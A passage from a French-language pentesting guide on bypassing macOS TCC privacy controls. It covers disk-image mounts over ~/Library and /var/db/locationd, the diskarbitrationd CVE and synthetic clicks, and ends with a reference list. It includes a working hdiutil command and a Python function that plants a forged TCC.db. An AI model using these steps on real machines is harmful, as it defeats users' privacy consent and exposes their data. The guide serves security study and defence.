# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Consultez l’**exploit complet** dans l’[**article original**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

Comme l’explique l’[article original](https://www.kandji.io/blog/macos-audit-story-part2), cette CVE exploitait `diskarbitrationd`.<sup>[[16]](#references)</sup>

La fonction `DADiskMountWithArgumentsCommon` du framework public `DiskArbitration` effectuait les vérifications de sécurité. Il était toutefois possible de les contourner en appelant directement `diskarbitrationd`, puis d’utiliser des éléments `../` dans le chemin ainsi que des liens symboliques.

Cela permettait à un attaquant d’effectuer des montages arbitraires à n’importe quel emplacement, y compris par-dessus la base de données TCC, grâce à l’entitlement `com.apple.private.security.storage-exempt.heritable` de `diskarbitrationd`.

### asr

L’outil **`/usr/sbin/asr`** permettait de copier l’intégralité du disque et de monter cette copie ailleurs en contournant les protections TCC.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - Services de localisation

Les services de localisation ne sont **pas** stockés dans une base de données TCC comme les autres services. Ils sont gérés par `locationd`, qui conserve sa propre liste d’autorisation dans **`/var/db/locationd/clients.plist`** :<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Chaque entrée est indexée par le client (identifiant de bundle ou chemin de l’exécutable) et comporte des champs tels que `Authorized`, `BundleId`, `Executable` et `Registered`.<sup>[[4]](#references)</sup>

Le fichier `clients.plist` lui-même est protégé par Sandbox/TCC et ne peut pas être modifié, même en tant que root — mais le **répertoire `/var/db/locationd/` n’était pas protégé contre les montages**. Un attaquant disposant des privilèges root pouvait donc créer une image disque contenant son propre `clients.plist` (avec son binaire marqué `Authorized`), la monter par-dessus le répertoire, puis redémarrer `locationd` pour que la fausse liste d’autorisation prenne effet.<sup>[[3]](#references)</sup>

> [!TIP]
> Il s’agit du même mécanisme que pour les contournements TCC `hdiutil`/`mount` ci-dessus : le *fichier* est protégé, mais le *répertoire qui le contient* ne l’est pas. On remplace donc le répertoire entier plutôt que le fichier.

## <span class="translation-source-anchor" id="par-les-apps-lancées-au-démarrage"></span><span class="translation-source-anchor" id="by-startup-apps"></span>Par les applications lancées au démarrage


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>Par grep

À plusieurs reprises, des fichiers stockent des informations sensibles telles que des adresses e-mail, des numéros de téléphone ou des messages... dans des emplacements non protégés (ce qu’Apple considère comme une vulnérabilité).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Clics synthétiques

Cela ne fonctionne plus, mais cela [**a fonctionné par le passé**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Une autre méthode utilise les [**événements CoreGraphics**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [CVE-2020–9934 : contournement du framework Transparence, consentement et contrôle (TCC) de macOS](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Contournement des protections de la vie privée des utilisateurs assurées par TCC sur macOS, par accident et délibérément](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - Contournement des services de localisation de TCC (rapport original)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Où est Carmen Sandiego dans le monde : exploitation abusive des services de localisation sur macOS](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131 : un contournement de TCC permet de voler des données sur iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c` (variables d’environnement SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - Droit autorisant les variables d’environnement DYLD](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - Notarisation : le runtime renforcé](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [Découverte d’un contournement zero-day de TCC dans le malware XCSSET](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0 : « Ce qui se passe sur votre Mac reste-t-il sur l’iCloud d’Apple ?! » - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Une nouvelle vulnérabilité de macOS, « powerdir », pourrait permettre un accès non autorisé aux données des utilisateurs](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Modifier le répertoire personnel et contourner TCC, alias CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Jouer de la musique et contourner TCC, alias CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Comment dévaliser un (Fire)fox](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 - Contournement de TCC avec Telegram sur macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji - Mise au jour de vulnérabilités d’Apple : audit de diskarbitrationd et storagekitd, partie 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle - Objective by the Sea v2.0 : clics synthétiques et interceptions d’événements CoreGraphics](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking - Preuve de concept](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow - Définir des variables d’environnement sur OS X](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit - CVE-2020-9771 : contournement de TCC et élévation de privilèges avec mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit - CVE-2021-30808 : contournement de TCC en montant un système de fichiers par-dessus la base de données TCC](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Plus de 20 façons de contourner les mécanismes de protection de la vie privée de macOS](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [Victoire par K.-O. contre TCC - Plus de 20 NOUVELLES façons de contourner les mécanismes de protection de la vie privée de MacOS](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [De Spotlight à Apple Intelligence — exploitation d’un 0day pour voler les données qui alimentent l’IA de macOS](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
